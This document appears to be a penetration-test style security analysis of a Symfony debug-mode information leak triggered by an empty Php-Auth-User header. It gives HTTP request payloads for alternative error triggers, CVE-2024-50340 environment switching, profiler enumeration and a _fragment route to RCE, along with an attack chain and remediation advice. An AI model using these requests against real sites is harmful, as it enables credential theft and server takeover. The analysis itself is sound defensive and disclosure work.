# Symfony Debug Mode Information Leak — Security Analysis

## Vulnerability Summary

**Type:** Information Disclosure via Debug Mode + Unhandled Exception
**Severity:** Critical
**Trigger:** Empty `Php-Auth-User:` header → `Undefined index: PHP_AUTH_PW` → 500 error with full environment dump

---

## Root Cause

### Layer 1: Symfony HttpFoundation Bug (ServerBag.php)

**File:** `vendor/symfony/http-foundation/ServerBag.php` line 95
**Method:** `ServerBag::getHeaders()`

```php
// VULNERABLE (pre-fix):
if (isset($this->parameters['PHP_AUTH_USER'])) {
    $headers['PHP_AUTH_USER'] = $this->parameters['PHP_AUTH_USER'];
    $headers['PHP_AUTH_PW'] = $this->parameters['PHP_AUTH_PW']; // Undefined index!
}
```

When Apache receives `Php-Auth-User:` header, it sets `PHP_AUTH_USER` in `$_SERVER` but does NOT set `PHP_AUTH_PW`. The code assumes both exist.

**Fix (PR [#44759](https://github.com/symfony/symfony/pull/44759), commit `4987fd1`):**
```php
$headers['PHP_AUTH_PW'] = $this->parameters['PHP_AUTH_PW'] ?? '';
// ...
'Basic '.base64_encode($headers['PHP_AUTH_USER'].':'.($headers['PHP_AUTH_PW'] ?? ''))
```

**Fixed in:**
- Symfony 4.4.36 (December 29, 2021)
- Symfony 5.4.x (backported)
- Symfony 6.0.2 (December 29, 2021)

**No CVE assigned** — treated as regular bug fix.

### Layer 2: Debug Mode in Production

`APP_DEBUG=1` and `APP_ENV=dev` on a production server causes Symfony's ExceptionHandler to render detailed error pages including the **entire `$_SERVER` superglobal** in stack traces.

---

## Leaked Information (from observed response)

| Category | Data |
|----------|------|
| APP_SECRET | Symfony application secret |
| DATABASE_URL | MySQL connection string with credentials |
| PROD_DB credentials | Production database username/password |
| API_DB credentials | API database username/password |
| FedEx API | Key, password, account number, meter number |
| Postmark | Email service credentials |
| Narvar API | Username and password |
| SSL Certificate | Domain, issuer, serial, validity dates |
| Server paths | Document root, script paths |
| Internal IPs | Server address |

---

## Alternative Trigger Techniques

### 1. PHP_AUTH_DIGEST Manipulation
```http
GET / HTTP/2
Host: target
Php-Auth-Digest: invalid_digest_value
```
Triggers different code path in `ServerBag::getHeaders()` that may also error.

### 2. Authorization Header Variants
```http
# Invalid Base64
Authorization: Basic %%%invalid%%%

# Empty Basic auth
Authorization: Basic Og==

# Username only (no colon)
Authorization: Basic dGVzdA==

# Malformed Digest
Authorization: Digest username="test"
```

### 3. CVE-2024-50340 — Environment Switching
**Condition:** `register_argc_argv=On` (DEFAULT in PHP Docker images)
**Affected:** Symfony < 5.4.46, < 6.4.14, < 7.1.7
```http
GET /?+--env=dev HTTP/1.1
Host: target
```
Forces ANY Symfony app into dev mode, even if `APP_ENV=prod`. Then:
- `/_profiler/` — All request logs, SQL queries, session data
- `/_profiler/phpinfo` — Full phpinfo() with all env vars
- `/_wdt/` — Web Debug Toolbar

### 4. Profiler Token Enumeration (when debug mode is on)
```http
GET /_profiler/ HTTP/2
GET /_profiler/latest HTTP/2
GET /_profiler/search?limit=100 HTTP/2
```
Each profiler record contains full request details including POST bodies.

### 5. _fragment Route → RCE
**Prerequisite:** `APP_SECRET` known (already leaked) + `_fragment` route enabled
```
GET /_fragment?_path=_controller%3D<controller>&_hash=<HMAC_SHA256_with_APP_SECRET>
```
Allows arbitrary controller invocation — **Remote Code Execution**.

### 6. Content-Type Parser Errors
```http
POST / HTTP/2
Content-Type: application/json

{invalid json

---

POST / HTTP/2
Content-Type: application/xml

<unclosed>
```

### 7. Forwarded Header Manipulation
```http
GET / HTTP/2
X-Forwarded-For:
X-Forwarded-Host:
X-Forwarded-Proto:
```

---

## Attack Chain

```
Step 1: Php-Auth-User: (empty) → 500 + full env dump
    ↓
Step 2: Extract APP_SECRET, DB credentials, API keys
    ↓
Step 3: /_fragment + APP_SECRET → RCE (if route enabled)
    ↓
Step 4: Direct DB access (if port 3306 is externally accessible)
    ↓
Step 5: Abuse FedEx/Postmark/Narvar APIs with leaked credentials
```

---

## Related CVEs

| CVE | Description | Fixed In |
|-----|-------------|----------|
| CVE-2024-50340 | Environment switching via query string | 5.4.46, 6.4.14, 7.1.7 |
| CVE-2019-18889 | Debug mode information disclosure | Various |
| CVE-2014-6061 | Authorization header parsing issue | 2.3.19, 2.4.9, 2.5.4 |

---

## Remediation Recommendations

| Priority | Action |
|----------|--------|
| **Immediate** | Set `APP_DEBUG=0` and `APP_ENV=prod` |
| **Immediate** | Rotate ALL leaked credentials |
| **High** | Upgrade Symfony to latest LTS (6.4.x or 7.x) |
| **High** | Upgrade PHP from 7.1 to 8.2+ |
| **High** | Block `/_profiler`, `/_wdt`, `/_fragment` at web server level |
| **Medium** | Set `register_argc_argv=Off` in php.ini |
| **Medium** | Use `php bin/console secrets:set` for credential management |
| **Medium** | Upgrade OpenSSL from 1.0.2k to 3.x |
| **Low** | Renew expired SSL certificate |

---

## Tools for Testing

- **[EOS (Enemies of Symfony)](https://github.com/nollium/CVE-2024-50340-eos-exploit)**: Automated profiler data extraction
- **[HackTricks - Symfony](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/symphony)**: Comprehensive Symfony pentesting guide

---

## References

- [Symfony PR #44759 — Fix notice when HTTP_PHP_AUTH_USER passed without pass](https://github.com/symfony/symfony/pull/44759)
- [Symfony Issue #1797 — RC6: Error with ServerBag and basic authentication](https://github.com/symfony/symfony/issues/1797)
- [Symfony Issue #17345 — ServerBag assumes PHP_AUTH_USER denotes Basic auth](https://github.com/symfony/symfony/issues/17345)
- [CVE-2024-50340 — Ability to change environment from query](https://symfony.com/blog/cve-2024-50340-ability-to-change-environment-from-query)
- [Looting Symfony with EOS — Synacktiv](https://www.synacktiv.com/en/publications/looting-symfony-with-eos.html)
- [Symfony Profiler Information Leakage — Beagle Security](https://beaglesecurity.com/blog/vulnerability/symfony-profiler-information-leakage.html)
